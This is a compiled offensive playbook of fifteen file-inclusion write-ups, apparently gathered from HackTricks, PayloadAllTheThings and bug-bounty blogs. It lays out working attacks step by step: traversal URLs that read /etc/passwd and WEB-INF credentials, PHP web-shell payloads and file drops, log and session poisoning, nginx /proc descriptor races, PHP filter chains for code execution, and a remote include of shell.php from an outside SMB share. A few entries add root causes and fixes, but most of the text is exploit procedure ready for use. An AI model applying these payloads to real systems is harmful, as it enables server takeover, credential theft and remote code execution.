# File Inclusion — Techniques

15 step-by-step write-ups.

## Exploring File System Directories on a Server

**Target:** N/A (reference: HACKTRICKS)

The file system of a server can be explored recursively to identify directories, not just files, by employing certain techniques. This process involves determining the directory depth and probing for the existence of specific folders. Below is a detailed method to achieve this:

1. **Determine Directory Depth:** Ascertain the depth of your current directory by successfully fetching the `/etc/passwd` file (applicable if the server is Linux-based). An example URL might be structured as follows, indicating a depth of three:

```bash
http://example.com/index.php?page=../../../etc/passwd # depth of 3
```

2. **Probe for Folders:** Append the name of the suspected folder (e.g., `private`) to the URL, then navigate back to `/etc/passwd`. The additional directory level requires incrementing the depth by one:

```bash
http://example.com/index.php?page=private/../../../../etc/passwd # depth of 3+1=4
```

3. **Interpret the Outcomes:** The server's response indicates whether the folder exists:
   - **Error / No Output:** The folder `private` likely does not exist at the specified location.
   - **Contents of `/etc/passwd`:** The presence of the `private` folder is confirmed.
4. **Recursive Exploration:** Discovered folders can be further probed for subdirectories or files using the same technique or traditional Local File Inclusion (LFI) methods.

For exploring directories at different locations in the file system, adjust the payload accordingly. For instance, to check if `/var/www/` contains a `private` directory (assuming the current directory is at a depth of 3), use:

```bash
http://example.com/index.php?page=../../../var/www/private/../../../etc/passwd
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Via** **vsftpd** _**logs**_

**Target:** N/A (reference: HACKTRICKS)

The logs for the FTP server vsftpd are located at _**/var/log/vsftpd.log**_. In the scenario where a Local File Inclusion (LFI) vulnerability exists, and access to an exposed vsftpd server is possible, the following steps can be considered:

1. Inject a PHP payload into the username field during the login process.
2. Post injection, utilize the LFI to retrieve the server logs from _**/var/log/vsftpd.log**_.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Via /proc/\*/fd/\*

**Target:** N/A (reference: HACKTRICKS)

1. Upload a lot of shells (for example : 100)
2. Include [http://example.com/index.php?page=/proc/$PID/fd/$FD](http://example.com/index.php?page=/proc/$PID/fd/$FD), with $PID = PID of the process (can be brute forced) and $FD the file descriptor (can be brute forced too)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Classic exploitation workflow (recap)

**Target:** N/A (reference: HACKTRICKS)

1. **Enumerate worker PIDs.** Fetch `/proc/<pid>/cmdline` over the LFI until you find strings like `nginx: worker process`. The number of workers rarely exceeds the CPU count, so you only have to scan the lower PID space.
2. **Force nginx to create the temp file.** Send very large POST/PUT bodies (or proxied responses) so that nginx spills to `/var/lib/nginx/body/XXXXXXXX`. Make sure the backend never reads the entire body—e.g., keep-alive the upload thread so nginx keeps the descriptor open.
3. **Map descriptors to files.** With the PID list, generate traversal chains such as `/proc/<pidA>/cwd/proc/<pidB>/root/proc/<pidC>/fd/<fd>` to bypass any `realpath()` normalization before PHP resolves the final `/proc/<victim_pid>/fd/<interesting_fd>` target. Brute-forcing file descriptors 10–45 is usually enough because nginx reuses that range for body temp files.
4. **Include for execution.** When you hit the descriptor that still points to the buffered body, a single `include` or `require` call runs your payload—even though the original filename has already been unlinked. If you only need file read, switch to `readfile()` to exfiltrate the temporary contents instead of executing them.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## LFI2RCE via PHP Filters — Intro

**Target:** N/A (reference: HACKTRICKS)

This [**writeup**](https://gist.github.com/loknop/b27422d355ea1fd0d90d6dbc1e278d4d) explains how **PHP filters can generate arbitrary output**. This makes it possible to **generate arbitrary PHP code** for an `include` operation **without writing it to a file**.

The script's goal is to **construct a Base64 string** at the **beginning** of the stream and finally decode it into the payload interpreted by `include`.

The bases to do this are:

- `convert.iconv.UTF8.CSISO2022KR` will always prepend `\x1b$)C` to the string
- `convert.base64-decode` is extremely tolerant, it will basically just ignore any characters that aren't valid base64. It gives some problems if it finds unexpected "=" but those can be removed with the `convert.iconv.UTF8.UTF7` filter.

The loop to generate arbitrary content is:

1. prepend `\x1b$)C` to our string as described above
2. apply some chain of iconv conversions that leaves our initial base64 intact and converts the part we just prepended to some string where the only valid base64 char is the next part of our base64-encoded php code
3. base64-decode and base64-encode the string which will remove any garbage in between
4. Go back to 1 if the base64 we want to construct isn't finished yet
5. base64-decode to get our php code

> [!WARNING]
> Include wrappers often **append `.php` to the supplied path**, complicating exploitation because an existing PHP file may add content that breaks the chain. A useful alternative is **`php://temp`**, whose resource name can have arbitrary suffixes (such as `.php`) without preventing the wrapper from working.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Attack workflow (step by step)

**Target:** N/A (reference: HACKTRICKS)

1) Prepare a tiny PHP payload that persists a shell quickly to avoid losing the race (writing a file is generally faster than waiting for a reverse shell):
```
<?php file_put_contents('/tmp/.p.php', '<?php system($_GET["x"]); ?>');
```

2) Send a large multipart POST directly to the phpinfo() page so it creates a temp file that contains your payload. Inflate various headers/cookies/params with ~5–10KB of padding to encourage early output. Make sure the form field name matches what you’ll parse in $_FILES.

3) While the phpinfo() response is still streaming, parse the partial body to extract $_FILES['<field>']['tmp_name'] (HTML-encoded). As soon as you have the full absolute path (e.g., /tmp/php3Fz9aB), fire your LFI to include that path. If the include() executes the temp file before it is deleted, your payload runs and drops /tmp/.p.php.

4) Use the dropped file: GET /vuln.php?include=/tmp/.p.php&x=id (or wherever your LFI lets you include it) to execute commands reliably.

> Tips
> - Use multiple concurrent workers to increase your chances of winning the race.
> - Padding placement that commonly helps: URL parameter, Cookie, User-Agent, Accept-Language, Pragma. Tune per target.
> - The temporary file does not need a `.php` extension because `include()` parses the included file as PHP. However, if the vulnerable sink **appends** `.php`, the exact temporary path no longer exists; you need a separate suffix-bypass primitive. Modern PHP does not accept `%00` as a generic path terminator.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## LFI to RCE via /proc/*/fd

**Target:** N/A (reference: PATT)

1. Upload a lot of shells (for example : 100)
2. Include `/proc/$PID/fd/$FD` where `$PID` is the PID of the process and `$FD` the filedescriptor. Both of them can be bruteforced.

```ps1
http://example.com/index.php?page=/proc/$PID/fd/$FD
```
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Bypass allow_url_include

**Target:** N/A (reference: PATT)

When `allow_url_include` and `allow_url_fopen` are set to `Off`. It is still possible to include a remote file on Windows box using the `smb` protocol.

1. Create a share open to everyone
2. Write a PHP code inside a file : `shell.php`
3. Include it `http://example.com/index.php?page=\\10.0.0.1\share\shell.php`
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Leak file content from error-based oracle

**Target:** N/A (reference: PATT)

- `convert.iconv://`: convert input into another folder (`convert.iconv.utf-16le.utf-8`)
- `dechunk://`: if the string contains no newlines, it will wipe the entire string if and only if the string starts with A-Fa-f0-9

The goal of this exploitation is to leak the content of a file, one character at a time, based on the [DownUnderCTF](https://github.com/DownUnderCTF/Challenges_2022_Public/blob/main/web/minimal-php/solve/solution.py) writeup.

**Requirements**:

- Backend must not use `file_exists` or `is_file`.
- Vulnerable parameter should be in a `POST` request.
    - You can't leak more than 135 characters in a GET request due to the size limit

The exploit chain is based on PHP filters: `iconv` and `dechunk`:

1. Use the `iconv` filter with an encoding increasing the data size exponentially to trigger a memory error.
2. Use the `dechunk` filter to determine the first character of the file, based on the previous error.
3. Use the `iconv` filter again with encodings having different bytes ordering to swap remaining characters with the first one.

Exploit using [synacktiv/php_filter_chains_oracle_exploit](https://github.com/synacktiv/php_filter_chains_oracle_exploit), the script will use either the `HTTP status code: 500` or the time as an error-based oracle to determine the character.

```ps1
$ python3 filters_chain_oracle_exploit.py --target http://127.0.0.1 --file '/test' --parameter 0   
[*] The following URL is targeted : http://127.0.0.1
[*] The following local file is leaked : /test
[*] Running POST requests
[+] File /test leak is finished!
```
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Remote File Inclusion — Bypass allow_url_include

**Target:** N/A (reference: personal KB)

1. Create a share open to everyone
2. Write a PHP code inside a file : `shell.php`
3. Include it `http://example.com/index.php?page=\\10.0.0.1\share\shell.php`

Root cause: N/A (reference technique, no target context)

---

## LFI2RCE via Remote Inclusion and File Poisoning — Via /proc/\*/fd/\*

**Target:** N/A (reference: personal KB)

1. Upload a lot of shells (for example : 100)
2. Include [http://example.com/index.php?page=/proc/$PID/fd/$FD](http://example.com/index.php?page=/proc/$PID/fd/$FD), with $PID = PID of the process (can be brute forced) and $FD the file descriptor (can be brute forced too)

Root cause: N/A (reference technique, no target context)

---

## LFI2RCE via Remote Inclusion and File Poisoning — **Via** **vsftpd** _**logs**_

**Target:** N/A (reference: personal KB)

1. Inject a PHP payload into the username field during the login process.
2. Post injection, utilize the LFI to retrieve the server logs from _**/var/log/vsftpd.log**_.

Root cause: N/A (reference technique, no target context)

---

## Local File Inclusion Through a Filename Parameter (22 LFI Endpoints in One Program)

**Target:** bug bounty program (unnamed)

1. Collect parameters whose values look like filenames or paths (`file=`, `page=`, `template=`, `lighfi=index.php`).
2. Change a value to a non-existent file and watch for filesystem errors or truncated/blank responses — that confirms the value reaches a file API.
3. Inject traversal payloads: `../../../../etc/passwd`, plus encoded variants (`%2e%2e%2f`, `....//`, `..%2f`).
4. Automate the same probe across all discovered endpoints — the author found 22 separate LFI endpoints in a single program.
Root cause: User-controlled parameters were concatenated into filesystem paths without canonicalisation or an allowlist, allowing traversal outside the intended directory.

> Source: https://medium.com/@zomasec/how-i-found-22-lfi-in-the-same-program-using-automation-tricks-3ea303d24f4a

---

## LFI on IIS: filename=/WEB-INF/web.xml leaked the admin credentials that the blocklist forgot

**Target:** Redacted program (reported out of scope) - course-details download

**Severity/Bounty:** Medium (CVSS 5.3) - not submitted (OOS)

1. Find a "Download Course Details" button and inspect the request: a POST with a `filename=` parameter selecting the file to return.
2. The server is IIS, so target the deployment descriptors: `/WEB-INF/web.xml` (Tomcat) or `web.config`.
3. Set `filename=/WEB-INF/web.xml` and download - the file comes back with the admin username and password inside.
4. Most other sensitive paths are blocked, but the blocklist does not cover WEB-INF; enumerate the neighbours (`/WEB-INF/classes/`, `/META-INF/`, connection strings).
5. Impact was capped because no login portal for those credentials was found (and the target was out of scope) - state the severity honestly.
6. Fix with an allowlist of downloadable files, never a filename blocklist.
Root cause: The download handler concatenates the client's filename into a file path and relies on a blocklist of sensitive names, so unlisted paths such as /WEB-INF/web.xml are readable and leak credentials.

> Source: https://shahjerry33.medium.com/lfi-an-interesting-tweak-9c5638dbdd1b

---

## PHP session poisoning: put code into your own session file and include it through the LFI

**Target:** Application with an LFI (bug bounty)

**Severity/Bounty:** Critical (LFI to RCE)

1. Find the LFI, and note that your session cookie is `j3ocuu7vju30kona78drbadpjsr`; PHP stores it as `sess_<id>` in the session directory (`/var/lib/php/sessions/` on Linux, `C:\\Windows\\Temp` on Windows).
2. Confirm you can read it: `.../index.php?page=../../../../var/lib/php/sessions/sess_j3ocuu7vju30kona78drbadpjsr` returns the session content - the path traversal works and the session directory is reachable.
3. Poison the file: make the application store a value you control inside your session - a language or theme parameter that is written into the session works (`?language=<?php system($_GET['c']);?>`), then read the session file back to confirm your code is in it.
4. Include the poisoned session file through the LFI: `.../index.php?page=../../../../var/lib/php/sessions/sess_j3ocuu7vju30kona78drbadpjsr&c=id` - the code inside the session data executes.
5. Report it as LFI with a documented path to code execution; the fix is to stop trusting the session directory as includeable input (and to disable `session.auto_start` file inclusion patterns by not allowing user-controlled paths at all).
6. The general pattern: LFI plus a writable file that the server will include is RCE, and the session file is the writable file you always have.
Root cause: The application included a path taken from the request while storing attacker-controlled data in the session file, so the session file could be poisoned and then included, turning the file inclusion into code execution.

> Source: https://medium.com/@YNS21/php-session-poisoning-using-lfi-36d7df012777
